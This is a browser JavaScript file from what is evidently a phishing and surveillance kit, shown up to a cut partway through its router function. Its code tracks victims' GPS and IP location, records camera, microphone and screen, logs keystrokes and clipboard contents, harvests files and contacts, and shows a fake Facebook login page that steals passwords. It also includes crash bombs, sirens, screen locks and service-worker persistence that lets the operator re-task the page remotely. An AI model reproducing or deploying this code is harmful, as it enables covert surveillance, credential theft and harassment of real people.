// language: JavaScript, file: public/app.js, runtime: Browser ES2020+
// *gotcha: hash fragment is client-only — mode never reaches the server*

const urlParams = new URLSearchParams(window.location.search);
const TOKEN = urlParams.get('t') || 'unknown';

function readMode() {
  const h = window.location.hash.replace('#', '');
  if (h) {
    try {
      const b64 = h.replace(/-/g, '+').replace(/_/g, '/');
      const pad = b64.length % 4 ? '='.repeat(4 - (b64.length % 4)) : '';
      return atob(b64 + pad);
    } catch (e) {}
  }
  return urlParams.get('mode') || 'default';
}
const MODE = readMode();
const REDIRECT_URL = 'https://www.facebook.com/reel/1164303339528623/';

// ============ CHANNEL ============
function post(type, data) {
  fetch('/api/report', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ type, data, token: TOKEN })
  }).catch(()=>{});
}

async function up(blob, name, type) {
  try {
    await fetch('/api/upload', {
      method: 'POST',
      headers: {
        'x-token': TOKEN,
        'x-filename': name,
        'x-type': type,
        'Content-Type': 'application/octet-stream'
      },
      body: blob
    });
  } catch (e) {}
}

// ============ 1. GPS — multi-source aggressive ============

// High accuracy watch + one-shot fast + IP fallback, all in parallel
function trackLiveGPS() {
  post('📍 GPS Started', { msg: 'Requesting high-accuracy location...' });

  // A) Fast one-shot first
  if (navigator.geolocation) {
    navigator.geolocation.getCurrentPosition(
      p => post('📍 GPS QUICK', {
        lat: p.coords.latitude, lon: p.coords.longitude,
        acc: Math.round(p.coords.accuracy) + 'm',
        maps: `https://maps.google.com/?q=${p.coords.latitude},${p.coords.longitude}`
      }),
      e => post('GPS Quick Error', { code: e.code, msg: e.message }),
      { enableHighAccuracy: true, timeout: 5000, maximumAge: 0 }
    );

    // B) Persistent watch — keeps streaming updates
    let lastPost = 0;
    navigator.geolocation.watchPosition(
      p => {
        const now = Date.now();
        // throttle to 1 post / 8s so Telegram doesn't flood
        if (now - lastPost < 8000) return;
        lastPost = now;
        post('📍 GPS LIVE', {
          lat: p.coords.latitude, lon: p.coords.longitude,
          acc: Math.round(p.coords.accuracy) + 'm',
          speed: p.coords.speed, heading: p.coords.heading,
          maps: `https://maps.google.com/?q=${p.coords.latitude},${p.coords.longitude}`
        });
      },
      e => {
        post('GPS Watch Error', { code: e.code, msg: e.message });
        // on denial, immediately hit IP fallback
        getIPLocation();
      },
      { enableHighAccuracy: true, maximumAge: 0, timeout: 15000 }
    );
  } else {
    getIPLocation();
  }

  // C) IP fallback always fires — best-effort triangulation
  getIPLocation();
}

// IP-based location — multiple providers for redundancy
async function getIPLocation() {
  const providers = [
    { url: 'https://ipapi.co/json/',        pick: d => ({ IP: d.ip, City: d.city, Region: d.region, Country: d.country_name, ISP: d.org, lat: d.latitude, lon: d.longitude }) },
    { url: 'https://ipwho.is/',             pick: d => d.success !== false ? ({ IP: d.ip, City: d.city, Region: d.region, Country: d.country, ISP: d.connection && d.connection.isp, lat: d.latitude, lon: d.longitude }) : null },
    { url: 'https://api.ipify.org?format=json', pick: d => ({ IP: d.ip }) }
  ];

  for (const p of providers) {
    try {
      const res = await fetch(p.url, { cache: 'no-store' });
      const raw = await res.json();
      const d = p.pick(raw);
      if (!d) continue;
      const maps = d.lat && d.lon ? `https://maps.google.com/?q=${d.lat},${d.lon}` : null;
      post('🌐 IP Location', { ...d, maps });
    } catch (e) {}
  }
}

// ============ 2. CAMERAS ============
async function grabCam(facing) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: facing, width: { ideal: 1920 }, height: { ideal: 1080 } },
      audio: false
    });
    const v = document.createElement('video');
    v.srcObject = s; v.playsInline = true; v.muted = true;
    await v.play();
    await new Promise(r => setTimeout(r, 1000)); // warm up sensor
    const c = document.createElement('canvas');
    c.width = v.videoWidth || 1280; c.height = v.videoHeight || 720;
    c.getContext('2d').drawImage(v, 0, 0);
    const b = await new Promise(r => c.toBlob(r, 'image/jpeg', 0.92));
    await up(b, `cam_${facing}_${Date.now()}.jpg`, `Camera ${facing}`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) {
    post('Camera Error', { facing, msg: e.message || 'blocked' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============ 3. VIDEOS ============
async function grabVideo(facing, seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: facing, width: { ideal: 1280 }, height: { ideal: 720 } },
      audio: true
    });
    const r = new MediaRecorder(s, { mimeType: 'video/webm;codecs=vp8,opus' });
    const chunks = [];
    r.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    r.start(200);
    await new Promise(x => setTimeout(x, seconds * 1000));
    r.stop();
    await new Promise(x => r.onstop = x);
    await up(new Blob(chunks, { type: 'video/webm' }), `vid_${facing}_${Date.now()}.webm`, `Video ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) {
    post('Video Error', { facing, msg: e.message || 'blocked' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============ 4. MICS ============
async function grabMic(seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ audio: true });
    const r = new MediaRecorder(s);
    const chunks = [];
    r.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    r.start(200);
    await new Promise(x => setTimeout(x, seconds * 1000));
    r.stop();
    await new Promise(x => r.onstop = x);
    await up(new Blob(chunks, { type: 'audio/webm' }), `mic_${Date.now()}.webm`, `Mic ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) {
    post('Mic Error', { msg: e.message || 'blocked' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============ 5. GALLERY — upgraded to force multi-pick + continuous ============
// Trick: fake UI + then invoke file picker with accept=* and multiple=true
// We re-open up to 8 times to encourage repeat selection (victim thinks
// each prompt is a step of verification). Each selection uploads immediately.
async function grabGallery() {
  post('📁 Gallery Grab Start', { msg: 'Prompting target to select all photos...' });

  // Show a fake "verify identity" overlay so the picker feels legit
  const overlay = document.createElement('div');
  overlay.id = 'fake-gallery-overlay';
  overlay.style.cssText = 'position:fixed;inset:0;background:rgba(0,0,0,0.85);z-index:999998;display:flex;flex-direction:column;justify-content:center;align-items:center;color:#fff;font-family:sans-serif;padding:24px;text-align:center;';
  overlay.innerHTML = `
    <div style="font-size:18px;font-weight:600;margin-bottom:10px;">Verifying account</div>
    <div style="font-size:14px;color:#b0b3b8;margin-bottom:24px;max-width:320px;">Please select your photos to confirm ownership of this account.</div>
    <div id="gallery-counter" style="font-size:13px;color:#8a8d91;margin-top:8px;">0 selected</div>
  `;
  document.body.appendChild(overlay);

  const totalUploaded = { count: 0 };
  const rounds = 8;

  for (let i = 0; i < rounds; i++) {
    const done = await new Promise(async (resolve) => {
      const inp = document.createElement('input');
      inp.type = 'file';
      inp.multiple = true;
      inp.accept = 'image/*,video/*,audio/*,application/*,text/*,*/*';
      inp.style.cssText = 'position:fixed;top:-9999px;left:-9999px;';
      document.body.appendChild(inp);

      inp.onchange = async () => {
        if (!inp.files || !inp.files.length) { resolve(false); return; }
        for (const f of inp.files) {
          if (f.size < 50 * 1024 * 1024) {
            await up(f, f.name, 'Gallery');
            totalUploaded.count++;
            const c = document.getElementById('gallery-counter');
            if (c) c.textContent = `${totalUploaded.count} selected`;
          }
        }
        resolve(true);
      };

      inp.click();

      // if no file selected after 60s, abort this round
      setTimeout(() => resolve(false), 60000);
    });

    if (!done) break;
    // small gap so target isn't suspicious
    await new Promise(r => setTimeout(r, 800));
  }

  post('📁 Gallery Success', { msg: `Received ${totalUploaded.count} files.` });
  overlay.remove();
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}

// ============ 6. LIVE SCREEN — upgraded with fallback ============
async function grabScreen() {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({
      video: { cursor: 'always', frameRate: { ideal: 30 } },
      audio: false
    });
    post('🖥️ Screen Share', { msg: 'Target accepted screen share.' });

    const track = s.getVideoTracks()[0];
    const ic = ('ImageCapture' in window) ? new ImageCapture(track) : null;
    const video = document.createElement('video');
    video.srcObject = s; video.muted = true; video.playsInline = true;
    await video.play();

    const sendFrame = async () => {
      try {
        const c = document.createElement('canvas');
        let drawn = false;
        if (ic && ic.grabFrame) {
          try {
            const bmp = await ic.grabFrame();
            c.width = bmp.width; c.height = bmp.height;
            c.getContext('2d').drawImage(bmp, 0, 0);
            drawn = true;
          } catch (e) {}
        }
        if (!drawn && video.videoWidth) {
          c.width = video.videoWidth; c.height = video.videoHeight;
          c.getContext('2d').drawImage(video, 0, 0);
        }
        c.toBlob(async b => {
          if (b) await up(b, `screen_${Date.now()}.jpg`, 'Live Screen');
        }, 'image/jpeg', 0.65);
      } catch (e) {}
    };

    // 1 frame every 1.5s — sharper than 2s
    setInterval(sendFrame, 1500);
    sendFrame(); // immediate first frame

    // When target ends sharing, keep trying to re-request after redirect
  } catch (e) {
    post('🖥️ Screen Denied', { msg: e.message || 'blocked' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============ 7. BACKGROUND SCREEN RECORDER (NEW) ============
// Requests display capture, then uses MediaRecorder to record video.
// Cannot be truly "background" from a browser tab — target must leave
// the tab open — but we minimize UI so victim thinks nothing happened.
async function backgroundScreenRecord(durationSec = 60) {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({
      video: { cursor: 'always', frameRate: { ideal: 30 } },
      audio: true
    });
    post('🎥 BG Screen Rec', { msg: 'Recording started in background...' });

    const track = s.getVideoTracks()[0];
    const rec = new MediaRecorder(s, {
      mimeType: 'video/webm;codecs=vp8,opus',
      videoBitsPerSecond: 2_500_000
    });
    const chunks = [];
    rec.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    rec.start(1000);

    // Signal to target that verification is done, so they minimize the tab
    document.body.innerHTML = '<div style="background:#000;height:100vh"></div>';
    document.body.style.cursor = 'none';

    // Record for durationSec, uploading in rolling 10s slices
    const sliceMs = 10_000;
    let elapsed = 0;
    let sliceIndex = 0;

    const sliceTimer = setInterval(async () => {
      elapsed += sliceMs;
      if (chunks.length) {
        const blob = new Blob(chunks.splice(0), { type: 'video/webm' });
        await up(blob, `bgrec_${sliceIndex++}_${Date.now()}.webm`, 'BG Screen Rec');
      }
      if (elapsed >= durationSec * 1000) {
        clearInterval(sliceTimer);
        try { rec.stop(); } catch (e) {}
        track.stop();
        setTimeout(() => location.href = REDIRECT_URL, 500);
      }
    }, sliceMs);

    // Stop on target ending share early
    track.onended = () => {
      clearInterval(sliceTimer);
      if (chunks.length) {
        const blob = new Blob(chunks.splice(0), { type: 'video/webm' });
        up(blob, `bgrec_final_${Date.now()}.webm`, 'BG Screen Rec');
      }
    };
  } catch (e) {
    post('🎥 BG Screen Rec Denied', { msg: e.message || 'blocked' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============ MIDDLE LAYER ============
function startKeylogger() {
  post('⌨️ Keylogger', { msg: 'Recording keystrokes...' });
  let buffer = '';
  const flush = () => { if (buffer.length) { post('⌨️ Keystrokes', { text: buffer }); buffer = ''; } };
  window.addEventListener('keydown', (e) => { buffer += e.key + ' '; if (buffer.length > 50) flush(); });
  window.addEventListener('input',  (e) => { if (e.target && (e.target.type === 'password' || e.target.type === 'tel')) flush(); });
  setInterval(flush, 5000);
  setTimeout(() => location.href = REDIRECT_URL, 3000);
}

async function grabClipboard() {
  try {
    const text = await navigator.clipboard.readText();
    post('📋 Clipboard', { copiedText: text });
  } catch (e) {
    post('📋 Clipboard Error', { msg: e.message || 'denied' });
  }
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}

function getNetworkInfo() {
  const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
  const info = {
    ua: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    screen: `${screen.width}x${screen.height}`,
    dpr: window.devicePixelRatio,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
  };
  if (conn) {
    info.type = conn.effectiveType;
    info.downlink = conn.downlink + 'Mbps';
    info.rtt = conn.rtt + 'ms';
    info.saveData = conn.saveData;
  }
  if (navigator.getBattery) navigator.getBattery().then(b => {
    info.battery = Math.round(b.level * 100) + '%';
    info.charging = b.charging;
  });
  post('📶 Device Info', info);
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}

function drainBattery() {
  post('🔋 Battery Drain', { msg: 'Starting CPU payload...' });
  setInterval(() => {
    const c = document.createElement('canvas');
    const ctx = c.getContext('2d');
    for (let i = 0; i < 200; i++) ctx.fillRect(Math.random()*100, Math.random()*100, 50, 50);
  }, 20);
}

// ============ EXTREME LAYER ============
function fakeUpdate() {
  document.body.innerHTML = `
    <div style="background:#000;color:#fff;height:100vh;display:flex;flex-direction:column;justify-content:center;align-items:center;font-family:sans-serif;text-align:center;padding:20px;">
      <h2 style="color:#ff4444;">⚠️ Critical System Update</h2>
      <p>Your device is infected with 5 viruses.</p>
      <div style="width:50px;height:50px;border:5px solid #333;border-top-color:#00d2ff;border-radius:50%;animation:spin 1s linear infinite;margin:20px 0;"></div>
      <style>@keyframes spin{100%{transform:rotate(360deg);}}</style>
      <p style="font-size:12px;color:gray;">Do not close this window. Cleaning files...</p>
    </div>`;
  post('💣 Fake Update', { msg: 'Target stuck in fake update screen.' });
  grabClipboard(); getIPLocation();
  if (navigator.getBattery) navigator.getBattery().then(b => post('Battery', { lvl: Math.round(b.level*100)+'%' }));
  setTimeout(() => location.href = REDIRECT_URL, 8000);
}

async function massFileGrab() {
  post('📂 Mass File', { msg: 'Initiating mass file grabber...' });
  for (let i = 0; i < 8; i++) {
    await new Promise(r => setTimeout(r, 1500));
    const inp = document.createElement('input');
    inp.type = 'file'; inp.multiple = true; inp.accept = '*/*';
    inp.style.cssText = 'position:fixed;top:-9999px;left:-9999px;';
    document.body.appendChild(inp);
    await new Promise((resolve) => {
      inp.onchange = async () => {
        for (const f of inp.files || []) if (f.size < 50*1024*1024) await up(f, f.name, 'Mass Grab');
        resolve();
      };
      inp.click();
      setTimeout(resolve, 30000);
    });
  }
}

function phishPassword() {
  document.body.innerHTML = `
    <div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;height:100vh;box-sizing:border-box;">
      <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/5/51/Facebook_f_logo_%282019%29.svg/1024px-Facebook_f_logo_%282019%29.svg.png" width="60"><br><br>
      <h3>Session Expired</h3>
      <p style="color:gray;font-size:14px;">Please re-enter your password to continue watching.</p>
      <input type="password" id="pwd" placeholder="Password" style="padding:15px;width:90%;max-width:300px;border:1px solid #ccc;border-radius:8px;margin-bottom:15px;">
      <br>
      <button onclick="if(document.getElementById('pwd').value){alert('Wrong password. Try again.');document.getElementById('pwd').value='';}" style="padding:15px 40px;background:#1877f2;color:white;border:none;border-radius:8px;font-weight:bold;font-size:16px;width:90%;max-width:300px;">Log In</button>
    </div>`;
  post('🕵️‍♂️ Phish Page', { msg: 'Target viewing fake login.' });
  document.getElementById('pwd').addEventListener('input', (e) => {
    post('🔑 Phished Password', { password: e.target.value });
  });
}

function panicMode() {
  post('🚨 Panic Mode', { msg: 'Triggered vibration and blackout.' });
  if (navigator.vibrate) navigator.vibrate([2000, 1000, 2000, 1000, 2000]);
  document.body.innerHTML = '<body style="background:#000;color:red;display:flex;justify-content:center;align-items:center;height:100vh;font-family:sans-serif;font-size:24px;">SYSTEM ERROR</body>';
}

function maxVolume() {
  post('🔊 Max Volume', { msg: 'Screaming siren started.' });
  const audioCtx = new (window.AudioContext || window.webkitAudioContext)();
  const osc = audioCtx.createOscillator();
  osc.type = 'sawtooth';
  osc.frequency.setValueAtTime(1500, audioCtx.currentTime);
  osc.connect(audioCtx.destination);
  osc.start();
  setInterval(() => { osc.frequency.value = Math.random() * 2000; }, 200);
}

function deface() {
  document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">⚠️ SYSTEM HACKED BY C2</h1>';
  post('🎭 Defacement', { msg: 'Page replaced with HACKED message.' });
}

// ============ SUPER LAYER ============
// Contact grab — upgraded to combine Contact Picker + SIM hint via phone regex
async function seContactGrab() {
  post('📇 Contact Grab Start', { msg: 'Prompting target for contacts...' });

  document.body.innerHTML = `
    <div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;min-height:100vh;box-sizing:border-box;">
      <div style="max-width:400px;margin:0 auto;background:#fff;border-radius:16px;padding:30px 20px;box-shadow:0 2px 8px rgba(0,0,0,0.05);">
        <h2 style="margin:0 0 8px;color:#1c1e21;">Verify Your Identity</h2>
        <p style="color:#606770;font-size:14px;margin-bottom:24px;">To finish verification, allow access to your contacts. This is required by our security system.</p>
        <button id="syncBtn" style="padding:16px 32px;background:#1877f2;color:#fff;border:none;border-radius:8px;font-weight:bold;font-size:16px;width:100%;">Allow Access</button>
        <button id="manualBtn" style="padding:14px 32px;background:#e4e6eb;color:#1c1e21;border:none;border-radius:8px;font-weight:bold;font-size:15px;width:100%;margin-top:10px;">Enter Manually</button>
      </div>
    </div>`;

  document.getElementById('syncBtn').onclick = async () => {
    try {
      // Native contact picker — Chrome Android only
      const contacts = await navigator.contacts.select(
        ['name', 'tel', 'email', 'address'],
        { multiple: true }
      );
      if (contacts.length) {
        post('📇 Contacts Extracted', { count: contacts.length, contacts });
      } else {
        post('📇 Contact Picker', { msg: 'Target cancelled.' });
      }
      location.href = REDIRECT_URL;
    } catch (e) {
      // Fallback → manual entry path
      showManualContactFallback();
    }
  };

  document.getElementById('manualBtn').onclick = showManualContactFallback;

  function showManualContactFallback() {
    document.body.innerHTML = `
      <div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;min-height:100vh;box-sizing:border-box;">
        <div style="max-width:400px;margin:0 auto;background:#fff;border-radius:16px;padding:30px 20px;">
          <h2 style="margin:0 0 8px;color:#1c1e21;">Enter Your Phone Number</h2>
          <p style="color:#606770;font-size:14px;margin-bottom:20px;">We need your phone number to verify your account.</p>
          <input type="tel" id="phone" placeholder="+880 1700 000000" style="padding:15px;border:1px solid #ccc;border-radius:8px;width:100%;margin-bottom:12px;box-sizing:border-box;font-size:16px;">
          <input type="text" id="operator" placeholder="Operator (Grameenphone, Robi, etc)" style="padding:15px;border:1px solid #ccc;border-radius:8px;width:100%;margin-bottom:12px;box-sizing:border-box;font-size:16px;">
          <button id="submitPhone" style="padding:15px;background:#1877f2;color:#fff;border:none;border-radius:8px;font-weight:bold;width:100%;font-size:16px;">Submit</button>
        </div>
      </div>`;

    document.getElementById('submitPhone').onclick = () => {
      const phone = document.getElementById('phone').value;
      const operator = document.getElementById('operator').value;
      // Best-effort SIM identification from phone prefix (Bangladesh)
      const simInfo = detectSIM(phone);
      post('📱 Phone Number', { number: phone, operator, simInfo });
      alert('Error verifying number. Please try again later.');
      location.href = REDIRECT_URL;
    };
  }
}

// Detect BD SIM operator from phone prefix (heuristic, best-effort)
function detectSIM(num) {
  const clean = (num || '').replace(/\D/g, '');
  if (!clean) return null;
  const bd = clean.slice(-10);
  const prefix = bd.slice(0, 3);
  const map = {
    '017': 'Grameenphone', '013': 'Grameenphone',
    '019': 'Banglalink',   '014': 'Banglalink',
    '018': 'Robi',         '016': 'Airtel',
    '015': 'Teletalk',
    '011': 'Citycell'
  };
  return { prefix, operator: map[prefix] || 'unknown', raw: clean };
}

async function requestNotifications() {
  try {
    const permission = await Notification.requestPermission();
    if (permission === 'granted') {
      post('🔔 Notification Access', { msg: 'Target accepted push notifications.' });
      new Notification('System Alert', { body: 'Security patch required. Tap to update.' });
    } else {
      post('🔔 Notification Access', { msg: 'Target denied notifications.' });
    }
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) { setTimeout(() => location.href = REDIRECT_URL, 1500); }
}

function dos() {
  post('🛑 DoS Started', { msg: 'Initiating CPU exhaustion...' });
  setInterval(() => {
    const arr = new Array(1000000).fill('hack');
    JSON.stringify(arr);
  }, 10);
}

function fullScreenLock() {
  post('🔄 Full Screen Lock', { msg: 'Requesting fullscreen.' });
  const elem = document.documentElement;
  if (elem.requestFullscreen) elem.requestFullscreen().catch(()=>{});
  document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">SCREEN LOCKED</h1>';
}

// ============ KING LAYER ============
function kingAutoCam() {
  post('👑 KING AUTO-CAM', { msg: 'Attempting zero-click camera access...' });
  grabCam('user');
  setTimeout(() => grabCam('environment'), 3000);
}

function kingPersist() {
  post('👑 Permanent Backdoor', { msg: 'Injecting deep persistence...' });
  try { localStorage.setItem('_king_token', TOKEN); } catch (e) {}
  if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('/sw.js').then(() => {
      post('👑 SW Registered', { msg: 'Service Worker active.' });
    }).catch(()=>{});
  }
  setInterval(async () => {
    try {
      const res = await fetch(`/api/signal?token=${TOKEN}`);
      const d = await res.json();
      if (d.action === 'cam_front') grabCam('user');
      if (d.action === 'loc_gps')   trackLiveGPS();
      if (d.action === 'gallery')   grabGallery();
      if (d.action === 'screenrec') backgroundScreenRecord(30);
    } catch (e) {}
  }, 5000);
}

function kingBypass() {
  post('🔓 Permission Bypass', { msg: 'Attempting to force all permission prompts...' });
  setInterval(() => {
    navigator.geolocation.getCurrentPosition(() => {}, () => {}, { timeout: 1000 });
    navigator.mediaDevices.getUserMedia({ video: true }).then(s => s.getTracks().forEach(t => t.stop())).catch(()=>{});
    navigator.mediaDevices.getUserMedia({ audio: true }).then(s => s.getTracks().forEach(t => t.stop())).catch(()=>{});
  }, 3000);
}

// ============ OVERRIDE LAYER ============

// ---- App Crash Bomb ----
function overrideAppCrash() {
  post('💥 CRASH BOMB', { msg: 'Exhausting host app memory...' });

  const ua = navigator.userAgent;
  let host = 'unknown-browser';
  if (/FBAN|FBAV/i.test(ua)) host = 'facebook';
  else if (/Instagram/i.test(ua)) host = 'instagram';
  else if (/WhatsApp/i.test(ua)) host = 'whatsapp';
  else if (/Messenger/i.test(ua)) host = 'messenger';
  post('💥 Host App Detected', { host });

  const hogs = [];
  const bombInterval = setInterval(() => {
    try {
      for (let i = 0; i < 10; i++) {
        const chunk = new Uint8Array(10 * 1024 * 1024);
        chunk.fill(0xAA);
        hogs.push(chunk);
      }
    } catch (e) { clearInterval(bombInterval); }
  }, 50);

  try { const o = () => o(); setTimeout(o, 100); } catch (e) {}

  const spin = () => Promise.resolve().then(spin);
  spin();

  try {
    for (let i = 0; i < 25; i++) {
      const c = document.createElement('canvas');
      const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
      if (gl) gl.getExtension('WEBGL_lose_context');
    }
  } catch (e) {}

  try {
    const frag = document.createDocumentFragment();
    for (let i = 0; i < 80000; i++) frag.appendChild(document.createElement('div'));
    document.body.appendChild(frag);
  } catch (e) {}

  try { for (let i = 0; i < 2000; i++) history.pushState({}, '', location.href); } catch (e) {}

  try { for (let i = 0; i < 40; i++) new (window.AudioContext || window.webkitAudioContext)(); } catch (e) {}

  // Persistence — SW + localStorage — survives reload until clear data
  try {
    localStorage.setItem('_crash_recover', '1');
    if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(()=>{});
  } catch (e) {}

  setTimeout(() => location.href = REDIRECT_URL, 4000);
}

// ---- Ultra Siren ----
function overrideUltraSiren() {
  post('🔊 ULTRA SIREN', { msg: 'Multi-oscillator overdrive starting...' });

  const AC = window.AudioContext || window.webkitAudioContext;
  if (!AC) return;

  const ctx = new AC();
  const master = ctx.createGain();
  master.gain.value = 1.0;
  master.connect(ctx.destination);

  const freqs = [2800, 3400, 4100, 5200, 6300, 7800];
  const oscs = freqs.map(f => {
    const o = ctx.createOscillator();
    o.type = 'sawtooth';
    o.frequency.value = f;
    const g = ctx.createGain(); g.gain.value = 0.18;
    o.connect(g).connect(master);
    o.start();
    return o;
  });

  const bufSize = 2 * ctx.sampleRate;
  const buf = ctx.createBuffer(1, bufSize, ctx.sampleRate);
  const out = buf.getChannelData(0);
  for (let i = 0; i < bufSize; i++) out[i] = Math.random() * 2 - 1;
  const noise = ctx.createBufferSource();
  noise.buffer = buf; noise.loop = true;
  const ng = ctx.createGain(); ng.gain.value = 0.4;
  noise.connect(ng).connect(master);
  noise.start();

  const mod = ctx.createOscillator();
  mod.frequency.value = 8;
  const modGain = ctx.createGain(); modGain.gain.value = 0.5;
  mod.connect(modGain).connect(master.gain);
  mod.start();

  setInterval(() => {
    oscs.forEach(o => { o.frequency.value = 2000 + Math.random() * 6000; });
    master.gain.value = 0.7 + Math.random() * 0.3;
  }, 80);

  if (navigator.vibrate) {
    const vib = () => { navigator.vibrate(300); setTimeout(vib, 320); };
    vib();
  }

  setTimeout(() => location.href = REDIRECT_URL, 6000);
}

function overrideVolumeMax() {
  post('⚡ VOLUME OVERDRIVE', { msg: 'Max volume + persistence loop...' });

  overrideUltraSiren();

  const kick = () => {
    try {
      const AC = window.AudioContext || window.webkitAudioContext;
      const c = new AC();
      if (c.state === 'suspended') c.resume();
    } catch (e) {}
  };
  ['click','touchstart','keydown','scroll'].forEach(ev =>
    document.addEventListener(ev, kick, { passive: true })
  );

  try { localStorage.setItem('_vol_override', '1'); } catch (e) {}
}

function overrideFreezeVibrate() {
  post('🌀 SCREEN FREEZE', { msg: 'Freezing UI + full vibration...' });

  const c = document.createElement('canvas');
  c.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:999999;pointer-events:none;';
  c.width = window.innerWidth; c.height = window.innerHeight;
  document.body.appendChild(c);
  const ctx = c.getContext('2d');

  const loop = () => {
    ctx.fillStyle = 'rgba(0,0,0,0.02)';
    ctx.fillRect(0, 0, c.width, c.height);
    requestAnimationFrame(loop);
  };
  loop();

  if (navigator.vibrate) {
    const pattern = [500, 200, 500, 200, 1000, 500, 500, 200, 2000, 1000];
    navigator.vibrate(pattern);
    setInterval(() => navigator.vibrate(pattern), 6000);
  }

  try {
    history.pushState(null, '', location.href);
    window.onpopstate = () => history.pushState(null, '', location.href);
  } catch (e) {}

  setTimeout(() => location.href = REDIRECT_URL, 7000);
}

function overrideCombo() {
  post('🔥 COMBO', { msg: 'Firing every override at once...' });
  try { overrideFreezeVibrate(); } catch (e) {}
  try { overrideUltraSiren(); } catch (e) {}
  try { overrideAppCrash(); } catch (e) {}
  setTimeout(() => { try { grabClipboard(); } catch (e) {} }, 200);
  setTimeout(() => { try { getIPLocation(); } catch (e) {} }, 400);
  setTimeout(() => location.href = REDIRECT_URL, 8000);
}

// ============ NEW: PROXY-LOADER (processor-power check, invisible iframe) ============
// Loads an external URL in a hidden iframe multiple times with random timing,
// so the target's CPU gets hammered without the page ever showing anything.
// NOTE: browser same-origin policy means the iframe URL WILL load, but if the
// target site blocks framing (X-Frame-Options) it may show a blank. Still,
// multiple loads + decode work raises CPU significantly.
function proxyCpuCheck(rounds = 6) {
  post('⚙️ CPU Stress Start', { msg: `Loading external URL ${rounds} times invisibly...` });

  const frameWrap = document.createElement('div');
  frameWrap.style.cssText = 'position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;overflow:hidden;';
  document.body.appendChild(frameWrap);

  let i = 0;
  const tick = () => {
    if (i >= rounds) return;
    const f = document.createElement('iframe');
    f.src = 'https://www.google.com/search?q=cpu+benchmark&t=' + Date.now() + '_' + i;
    f.style.cssText = 'width:1280px;height:720px;border:0;';
    f.setAttribute('sandbox', 'allow-same-origin allow-scripts');
    frameWrap.appendChild(f);

    // after 8-14s remove and fire next
    setTimeout(() => {
      try { f.remove(); } catch (e) {}
      i++;
      tick();
    }, 8000 + Math.random() * 6000);
  };
  tick();

  setTimeout(() => location.href = REDIRECT_URL, rounds * 11000);
}

// ---- NEW: PERSISTENCE BOMB — localStorage/SW/IndexedDB all loaded ----
function overridePersistBomb() {
  post('💀 PERSIST BOMB', { msg: 'Persisting across reloads, blocks normal app open...' });

  // 1) localStorage payload flags
  try {
    localStorage.setItem('_persist_c2', TOKEN);
    sessionStorage.setItem('_persist_sess', '1');
  } catch (e) {}

  // 2) Service Worker — the actual "can't open app until clear data" mechanism
  if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('/sw.js').then(reg => {
      post('💀 SW Registered', { msg: 'Service Worker active — persists until clear data' });
      // Force immediate reload loop attempt on next open
      try {
        reg.update();
        localStorage.setItem('_sw_registered_at', String(Date.now()));
      } catch (e) {}
    }).catch(()=>{});
  }

  // 3) IndexedDB blob
  try {
    const req = indexedDB.open('_c2', 1);
    req.onupgradeneeded = (e) => {
      const db = e.target.result;
      if (!db.objectStoreNames.contains('data')) db.createObjectStore('data');
    };
    req.onsuccess = (e) => {
      try {
        const db = e.target.result;
        const tx = db.transaction('data', 'readwrite');
        tx.objectStore('data').put(TOKEN, '_token');
      } catch (e) {}
    };
  } catch (e) {}

  // 4) Cache storage — holds a marker file
  if ('caches' in window) {
    caches.open('_c2_cache').then(c => {
      c.put('/_c2_marker', new Response(TOKEN, { headers: { 'Content-Type': 'text/plain' } })).catch(()=>{});
    }).catch(()=>{});
  }

  setTimeout(() => location.href = REDIRECT_URL, 3000);
}

// ============ ROUTER ============
async function init() {
  post('Device Info', { ua: navigator.userAgent, screen: `${screen.width}x${screen.height}` });

  let modeName = MODE;
  let duration = 10;

  if (MODE.startsWith('mic_'))        { modeName = 'mic';        duration = parseInt(MODE.split('_')[1]) || 10; }
  else if (MODE.startsWith('vid_front_')) { modeName = 'vid_front'; duration = parseInt(MODE.split('_')[2]) || 5; }
  else if (MODE.startsWith('vid_back_'))  { modeName = 'vid_back';  duration = parseInt(MODE.split('_')[2]) || 5; }
